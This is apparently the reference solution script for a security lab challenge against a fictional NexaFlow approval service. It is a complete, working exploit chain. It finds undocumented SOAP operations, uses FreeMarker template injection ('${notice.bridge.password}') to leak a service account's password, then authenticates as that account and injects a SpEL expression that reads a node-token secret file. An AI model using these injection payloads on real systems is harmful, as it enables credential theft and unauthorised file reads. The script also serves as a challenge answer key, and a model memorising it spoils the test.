#!/usr/bin/env python3
"""SOAP-INS-02 Approval bridge: a notice preview to the ERP bridge's service account. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. page   Operations -> Approval integrations names the ERP approval bridge's service account (approvals-bridge),
          its endpoint (ApprovalService) and its authentication; the password is not shown. The WSDL lists
          PreviewNotice and EvaluateRouting, which the Developers page leaves out; EvaluateRouting's binding
          references ServiceAccountPolicy (a WS-Security UsernameToken).
2. SOAP   PreviewNotice renders notice templates (FreeMarker) with a notice object that also carries the bridge's
          connection: ${notice.bridge.password} prints the service account's password.
3. SOAP   EvaluateRouting, authenticated as approvals-bridge, evaluates routing conditions as SpEL with a
          StandardEvaluationContext (the bridge is trusted): T(java.nio.file.Files).readString(...) reads the
          node token.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 2).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/ApprovalService"
NS = "urn:nexaflow:approvals"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
WSDL_NS = "http://schemas.xmlsoap.org/wsdl/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PASSWORD_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"
BRIDGE_ACCOUNT = "approvals-bridge"
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
LEGIT_CONDITION = "amount > 5000 and department == 'Operations'"
ESCAPE = (f"T(java.nio.file.Files).readString(T(java.nio.file.Path).of('{TOKEN_FILE}'))")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        page = self.page("/login")
        token = re.search(r'name="csrf_token" value="([^"]+)"', page).group(1)
        data = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": html.unescape(token)}).encode()
        self.opener.open(self.base + "/login", data, timeout=60).read()
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def soap(self, op: str, body: str, *, account: tuple[str, str] | None = None) -> SoapAnswer:
        """An ApprovalService call: with the API key, or as a service account (WS-Security UsernameToken)."""
        header, headers = "", {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{op}"'}
        if account is None:
            headers["X-API-Key"] = self.key
        else:
            name, password = (html.escape(v, quote=False) for v in account)
            header = (f'<soap:Header><wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken>'
                      f"<wsse:Username>{name}</wsse:Username>"
                      f'<wsse:Password Type="{PASSWORD_TEXT}">{password}</wsse:Password>'
                      "</wsse:UsernameToken></wsse:Security></soap:Header>")
        data = (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
                f"{header}<soap:Body>{body}</soap:Body></soap:Envelope>").encode()
        req = urllib.request.Request(self.base + SERVICE, data=data, method="POST", headers=headers)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def preview(nf: NexaFlow, template: str) -> SoapAnswer:
    return nf.soap("PreviewNotice", f'<a:PreviewNotice xmlns:a="{NS}"><template>{html.escape(template, quote=False)}'
                                    "</template></a:PreviewNotice>")


def route(nf: NexaFlow, password: str, condition: str, account: str = BRIDGE_ACCOUNT) -> SoapAnswer:
    return nf.soap("EvaluateRouting", f'<a:EvaluateRouting xmlns:a="{NS}"><condition>'
                                      f"{html.escape(condition, quote=False)}</condition></a:EvaluateRouting>",
                   account=(account, password))


def step1_bridge(nf: NexaFlow) -> list[str]:
    page = nf.page("/approvals/integrations")
    if BRIDGE_ACCOUNT not in page or "/soap/ApprovalService" not in page:
        raise Blocked("step 1: no integration with a service account on the Approval integrations page")
    auth = re.search(r"<dt>Authentication</dt><dd>([^<]+)</dd>", page)
    wsdl = ET.fromstring(nf.page(SERVICE + "?wsdl").encode())
    operations = sorted({op.get("name") for op in wsdl.iter(f"{{{WSDL_NS}}}operation")})
    documented = nf.page("/developers")
    hidden = [op for op in operations if op not in documented]
    print(f"[1] Approval integrations: service account {BRIDGE_ACCOUNT}, {auth.group(1) if auth else '?'}, "
          f"endpoint /soap/ApprovalService")
    print(f"    WSDL operations {operations}; not on the Developers page: {hidden}")
    if "PreviewNotice" not in hidden or "EvaluateRouting" not in hidden:
        raise Blocked("step 1: the WSDL holds no undocumented operations")
    return hidden


def step2_bridge_password(nf: NexaFlow) -> str:
    legit = preview(nf, "Request ${notice.request.number}: ${notice.request.amount} ${notice.request.currency}")
    if legit.fault is not None:
        raise Blocked(f"step 2: PreviewNotice failed ({legit.status}: {legit.fault})")
    keys = preview(nf, "<#list notice?keys as k>${k} </#list>")
    held = (keys.value("html") or keys.fault or "").strip()
    print(f"[2] PreviewNotice: {legit.value('html')!r}; notice holds: {held}")
    r = preview(nf, "${notice.bridge.account} ${notice.bridge.password}")
    shown = (r.value("html") or "").split()
    if r.fault is not None or len(shown) != 2 or not re.fullmatch(r"[0-9a-f]{20}", shown[1]):
        raise Blocked(f"step 2: the notice does not print the bridge's password ({r.status}: {r.fault})")
    print(f"[2] PreviewNotice ${{notice.bridge.account}} ${{notice.bridge.password}}: {shown[0]} {shown[1]}")
    return shown[1]


def step3_node_token(nf: NexaFlow, password: str) -> str:
    wrong = route(nf, "0" * len(password), "amount > 0")
    legit = route(nf, password, LEGIT_CONDITION)
    if legit.fault is not None:
        raise Blocked(f"step 3: EvaluateRouting did not accept the bridge's password ({legit.status}: {legit.fault})")
    print(f"[3] EvaluateRouting as {BRIDGE_ACCOUNT}: wrong password -> {wrong.status} {wrong.fault!r}; "
          f"{LEGIT_CONDITION} -> matched={legit.value('matched')} (request {legit.value('requestNumber')})")
    r = route(nf, password, ESCAPE)
    token = TOKEN_RE.search(r.value("result") or "") if r.fault is None else None
    if not token:
        raise Blocked(f"step 3: the routing condition did not reach the node token ({r.status}: {r.fault})")
    print(f"[3] EvaluateRouting {ESCAPE}\n    -> {r.value('result').strip()}")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_bridge(nf)
    password = step2_bridge_password(nf)
    return step3_node_token(nf, password)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the approval service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
